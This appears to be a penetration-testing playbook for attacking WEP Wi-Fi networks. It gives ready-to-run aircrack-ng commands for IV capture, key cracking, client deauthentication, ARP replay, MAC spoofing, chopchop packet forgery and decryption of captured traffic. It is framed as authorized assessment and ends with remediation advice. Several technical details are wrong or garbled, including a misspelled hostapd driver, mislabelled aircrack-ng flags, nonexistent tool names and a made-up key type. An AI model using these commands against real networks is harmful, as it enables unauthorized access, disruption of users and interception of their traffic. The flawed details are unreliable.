# WEP Wireless Field Playbook

## Scope and severity model

| Item | Guidance |
|---|---|
| Finding | WEP encryption present on an in-scope wireless segment |
| Severity | **Critical** — network is cryptographically broken by design |
| Exploit required? | **No.** Presence alone justifies the finding |
| Common misconfiguration reports | "Uses WEP instead of WPA2/WPA3" |
| False negatives | WEP shown as `WEP` in `airodump-ng`; some stacks report `WEP TKIP` or `WEP40/WEP104` |
| Do not confuse with | `WPA`, `WPA2`, `WPA3`, `WEP` in *proprietary vendor naming* (verify by packet capture, not by label) |

Report WEP existence **before** attempting active key recovery. Key recovery adds traffic to the target and risks noise in a shared environment; it is optional evidence, not a precondition for the finding.

## How WEP fails (operator's mental model)

Frame protection as implemented by WEP:

```
plaintext || CRC32(plaintext) XOR RC4(IV || shared_WEP_key)
```

| Design failure | Operational consequence |
|---|---|
| 24-bit IV, sent in cleartext in the 802.11 header | Busy networks reuse IVs within minutes to hours |
| IV reuse | Two ciphertexts XORed with related RC4 keystreams expose plaintext relationships |
| RC4 key scheduling bias | Statistical leakage from many IVs enables key recovery without brute force |
| Unkeyed, linear CRC-32 (ICV) | Predictable plaintext bits can be flipped and the encrypted ICV adjusted — packet forgery without the key |
| Static shared key, no per-packet nonce | No forward secrecy; compromise of one key exposes all past/future traffic |
| MAC filtering / Shared Key Authentication | Cosmetic only; neither restores confidentiality |
| Long key (104-bit) | Does not repair any of the above; only slows IV collisions |

Recovery tooling (PTW-style) needs *many* IVs, not keyspace search. IV count is the limiting factor, so the operational goal is **maximizing distinct IV capture**, not "trying passwords".

## Preconditions and tooling

| Requirement | Detail |
|---|---|
| Radio | Adapter with monitor mode + packet injection; some modern chipsets/refurbished firmware refuse WEP |
| Driver | Must support monitor mode for WEP frames; test injection before relying on it |
| Toolkit | `airmon-ng`, `airodump-ng`, `aireplay-ng`, `aircrack-ng` (aircrack-ng suite) |
| Lab | Second adapter/radio for client association, or a dedicated WEP-capable router |
| Lawful basis | Written authorization naming the target SSID/BSSID and band; WEP labs also need a channel allowed by local radio rules (13 ch / 802.11b) |
| Verification | `tcpdump -i wlan0mon -c 20` to confirm real WEP data frames (802.11 subtype data, Protected Bit set, WEP IV present) |

```bash
# Confirm suite presence and radio claims
aircrack-ng --help | head -40
sudo airmon-ng
iw list | grep -A5 "Supported interface modes"
```

---

## Create a WEP lab access point

**When to use:** The client refuses to associate, or you need to prove the attack works before touching the target. Build the lab first; a working lab isolates toolchain bugs from target-specific issues.

1. Prefer the fastest reliable path: a spare router/AP with a firmware option labeled "WEP" (both 64-bit and 128-bit should be offered), or `airbase-ng` if its help lists WEP key flags in your build.

```bash
airbase-ng --help | grep -i -E "wep|key|ssid"
```

2. Alternative: a Linux AP with `hostapd` + `wpa_supplicant` in legacy `wext` mode (hostapd needs `wpa_supplicant` to drive WEP on many builds; modern kernels may have dropped `wext` support).

`/etc/hostapd/hostapd.conf`:

```
interface=wlan0
driver=n80211
ssid=WEP-LAB
hw_mode=g
channel=6
ieee80211n=0
auth_algs=1
wpa_key_mgmt=NONE
wep_default_key=0
wep_key_0=6865726d616e
```

`/etc/wpa_supplicant/wpa_supplicant.conf`:

```
network={
    ssid="WEP-LAB"
    wep_key0="6865726d616e"
    wep_tx_keyidx=0
}
```

3. Bring the stack up.

```bash
sudo wpa_supplicant -B -c /etc/wpa_supplicant/wpa_supplicant.conf -d -D wext
sudo hostapd /etc/hostapd/hostapd.conf
```

4. Assert the lab AP is actually emitting WEP (not open) before attacking it.

```bash
sudo airmon-ng start wlan0
sudo airodump-ng wlan0mon
```

5. Expected: SSID `WEP-LAB` listed with `WEP` in the `ENC` column and a 3-digit BSSID in the `AUTH` column.

---

## Connect as a client to the WEP network

**When to use:** You need an associated client to generate traffic, to test a client-side association path, or to validate that a recovered key actually grants access.

1. Legacy path with `wireless-tools` (still present on many minimal images):

```bash
sudo iwconfig wlan1 essid WEP-LAB key 6865726d616e
sudo iwconfig wlan1
sudo dhclient wlan1
```

2. `wpa_supplicant` path (preferred on modern systems):

```bash
sudo wpa_supplicant -B -i wlan1 -c /etc/wpa_supplicant/wpa_supplicant.conf -d
sudo dhclient wlan1
```

3. Verify encryption is negotiated as WEP and the key is installed:

```bash
iwconfig wlan1
sudo iwlist wlan1 scan | grep -A2 "ESSID:\"WEP-LAB\""
```

4. Confirm IP reachability and start light traffic generation to create IVs:

```bash
ping -c 5 <gateway-ip>
```

5. Notes:
   - If the AP is configured for **Shared Key Authentication**, association fails until the correct key is known — the client cannot authenticate without it.
   - If the AP filters by MAC, the client must first present an allowed source MAC (see the MAC-filter technique).
   - On the target network, use only the second adapter for the client role; the first stays in monitor mode.

---

## Passive IV capture

**When to use:** The target is in range and quiet enough to accumulate IVs. This is the default first move — it is low-impact and requires no injection.

1. Put the monitoring adapter in monitor mode and record the interface it creates.

```bash
sudo airmon-ng start wlan0
# note the reported monitor interface, e.g. wlan0mon
```

2. Confirm monitor mode took effect (MAC is randomized; mode shows `Monitor`).

```bash
iwconfig wlan0mon
```

3. Start a capture scoped to the target channel, writing to a PCAP.

```bash
sudo airodump-ng -c 6 -w wep.cap wlan0mon
```

4. In the capture list, read off `BSSID`, `STATION`, `channel`, and the `ENC` column. The station column lists associated clients — pick a target with heavy traffic.

5. Keep the capture running and watch the IV counter grow in the `airodump-ng` summary; each new packet is one more sample for the statistical attack.

6. Confirm distinct IVs are actually accumulating (reused IVs waste capture time):

```bash
sudo tshark -r wep.cap -Y "wlan.fc.type_subtype == 0x08" -T fields -e wlan.wep.iv | sort | uniq -c | sort -rn | head
```

---

## PTW key recovery (aircrack-ng)

**When to use:** You have a capture with enough distinct IVs and need the actual key to prove access or to decrypt traffic. Requires 104-bit WEP for the full key; 40-bit keys fall out far sooner.

1. Recommended IV thresholds (higher = faster, longer capture):

| Key length | Distinct IVs needed | Notes |
|---|---|---|
| 40-bit | ~2,000–5,000 | Sometimes solved with far fewer |
| 104-bit | ~40,000+ | `airodump-ng` reports progress as a percentage |
| 128-bit with MKAP | higher than 104-bit | Rare; confirm with the target owner |

2. Run the attack against the capture. `-N` selects the PTW attack (statistical, IV-driven); `-K` restricts to PTW only.

```bash
sudo aircrack-ng -N wep.cap
```

3. If multiple BSSIDs are present, point at the target specifically:

```bash
sudo aircrack-ng -N -b <target-BSSID> wep.cap
```

4. Force a specific key length when the auto-detection stalls:

```bash
sudo aircrack-ng -N -n 104 wep.cap
```

5. Read the result: `KEY FOUND! [...]` plus the key in hex. Record the capture filename, IV count, and timestamp as evidence.

6. If progress stalls, the limiting factor is **IV diversity**, not CPU. Go back to passive capture or use the replay techniques below to force new-IV traffic, then re-run `aircrack-ng -N` on the combined capture.

---

## Deauthentication to force client re-association

**When to use:** The target is quiet, or the client must reconnect to your controlled AP/association to generate fresh IVs or to drop an authenticated session. Noise impact: disruptive to clients; keep it brief and rate-limited.

1. Identify the AP and one client from the passive capture.

```bash
sudo airodump-ng -c 6 wlan0mon
```

2. Send a single deauth frame.

```bash
sudo aireplay-ng -0 1 -a <target-BSSID> -c <client-MAC> wlan0mon
```

3. Confirm the client re-associated (the STATION column repopulates, or the client reconnects and issues new traffic).

4. Repeat sparingly in a loop only if needed; each cycle forces new handshake/traffic with fresh IVs:

```bash
sudo aireplay-ng -0 5 -a <target-BSSID> -c <client-MAC> wlan0mon
```

5. Combine with the passive capture to keep harvesting IVs while forcing reconnects.

---

## ARP replay (traffic generation for IV collection)

**When to use:** The network is idle and no passive IVs are accumulating, or the target offers no clients to deauth. This is the classic IV-generation technique; it is intrusive because it injects and replays frames.

1. Capture enough to identify a client and the gateway IP (from DHCP/ARP traffic, or by deauthing once and watching the client's traffic).

```bash
sudo airodump-ng -c 6 -w wep.cap wlan0mon
```

2. Run the ARP replay against a specific client. `-3` performs interactive ARP request replay; you will be asked to specify the source MAC and gateway MAC.

```bash
sudo aireplay-ng -3 -b <target-BSSID> -h <client-MAC> wlan0mon
```

3. Watch the capture window for a rapid IV counter increase.

4. Stop replaying once enough IVs are captured; then run the PTW attack:

```bash
sudo aircrack-ng -N wep.cap
```

5. Caveats: requires the AP to bridge and forward the replayed ARP requests; some APs or switched/segmented networks suppress it. If replay fails, fall back to deauth-driven client traffic or a longer passive capture.

---

## MAC filtering bypass

**When to use:** `airodump-ng` shows the AP as `WEP` but association fails, and the target policy indicates MAC allowlisting. The filter is a client-side admission control, not encryption.

1. Confirm the filter exists (failed association despite correct key, or AP visible but no association).

```bash
sudo aireplay-ng -1 3 -e <target-SSID> -a <target-BSSID> wlan0mon
```

2. Try the most common allowlist bypass: spoof a MAC of an associated client.

```bash
sudo airmon-ng stop wlan0mon
sudo airmon-ng start wlan0
sudo macchanger -a wlan0
```

3. Re-associate with the target SSID using the current adapter MAC.

```bash
sudo aireplay-ng -1 5 -e <target-SSID> -a <target-BSSID> wlan0mon
```

4. If a specific MAC is allowlisted, set that MAC explicitly rather than a random one:

```bash
sudo macchanger -m <allowlisted-MAC> wlan0
```

5. Verify with the capture list that the AP now shows an associated station.

---

## Chopchop / packet forgery without the key

**When to use:** You need to demonstrate impact without recovering the key, or you need to force a single decrypted packet (an ARP reply) to bootstrap ARP replay. This exploits the unkeyed ICV.

1. Capture traffic and obtain an encrypted packet to attack (an ARP request from a client is ideal).

```bash
sudo airodump-ng -c 6 -w wep.cap wlan0mon
```

2. Run the chopchop attack and select the target packet from the interactive list.

```bash
sudo aireplay-ng -5 wlan0mon
```

3. The tool guesses the trailing plaintext bytes and adjusts the encrypted ICV; a successful run yields a decrypted packet.

4. Save the resulting decrypted packet — it supplies the ARP request needed for replay.

5. Use it with the ARP replay technique:

```bash
sudo aireplay-ng -3 -b <target-BSSID> -h <client-MAC> wlan0mon
```

6. If the ICV fails (older implementations or non-standard hardware), retry against a different captured packet; some chipsets alter the encrypted ICV format.

---

## Decrypt captured traffic with a recovered key

**When to use:** The key is recovered and you need to show readable payload contents as evidence of confidentiality loss.

1. Inject the key into the capture.

```bash
sudo aircrack-ng -N wep.cap
# note the "KEY FOUND" hex string
```

2. Decrypt with `airdecrypt`.

```bash
sudo aircrack-ng -K -N wep.cap   # confirm key/IV stats
sudo airdecap -e <hex-key> wep.cap
```

3. Inspect plaintext in the decrypted capture.

```bash
sudo tshark -r wep-dec.cap -Y "http || dns || tcp" -T fields -e http.host -e dns.qry.name
```

4. Retain the decrypted capture as proof; redact sensitive content in the report.

---

## Verification and evidence collection

1. Confirm the WEP claim independently of the client's own reporting.

```bash
sudo tcpdump -i wlan0mon -w wep-verify.cap -c 200
tshark -r wep-verify.cap -Y "wlan.fc.type_subtype == 0x08 && wlan.wep.iv" -c 5 -T fields -e wlan.bssid -e wlan.sa -e wlan.wep.iv
```

2. Evidence set for the report:

| Artifact | Source |
|---|---|
| `airodump-ng` listing with `ENC = WEP` | Passive capture screen |
| PCAP containing 802.11 data frames with WEP IVs | `wep.cap` |
| `aircrack-ng` output showing `KEY FOUND` | IV-collection run |
| Decrypted payload excerpt | `wep-dec.cap` |

3. Assert, in the report, the three conditions that make the finding critical:

| Condition | WEP | WPA2-AES | WPA3 |
|---|---|---|---|
| Key rotation / per-packet nonce | No | Yes | Yes |
| Integrity protection against forgery | No (linear, unkeyed CRC) | Yes (AEAD) | Yes |
| Confidentiality | Broken by IV reuse | Holds | Holds |

4. Recommended remediation: replace with WPA3-SAE (or WPA2-AES at minimum), disable WEP and legacy TKIP, and if a legacy client must be supported, isolate it on a dedicated VLAN with an application-layer VPN.

---

## Operator safety notes

| Action | Impact |
|---|---|
| Passive capture | Negligible; passive radio observation |
| Deauth (`aireplay-ng -0`) | Disrupts client connectivity; brief and targeted |
| ARP replay (`-3`) | Injective; generates sustained traffic |
| Chopchop (`-5`) | Injective; forges one frame |
| Key recovery | May expose third-party traffic in the capture; redact |

- Do not deauth or replay on frequencies/bands the engagement excludes, and not on adjacent BSSIDs in shared space.
- Keep injection volume as low as possible; each replayed frame is visible to the AP operator and to IDS systems.
- Prefer the target's own client for traffic generation; you only need injection when the network is idle.
- WEP key recovery output is a live credential for the target network — store it in the engagement's encrypted evidence store, not in chat or ticket text.
- Never reuse a recovered key or lab passphrase across engagements.
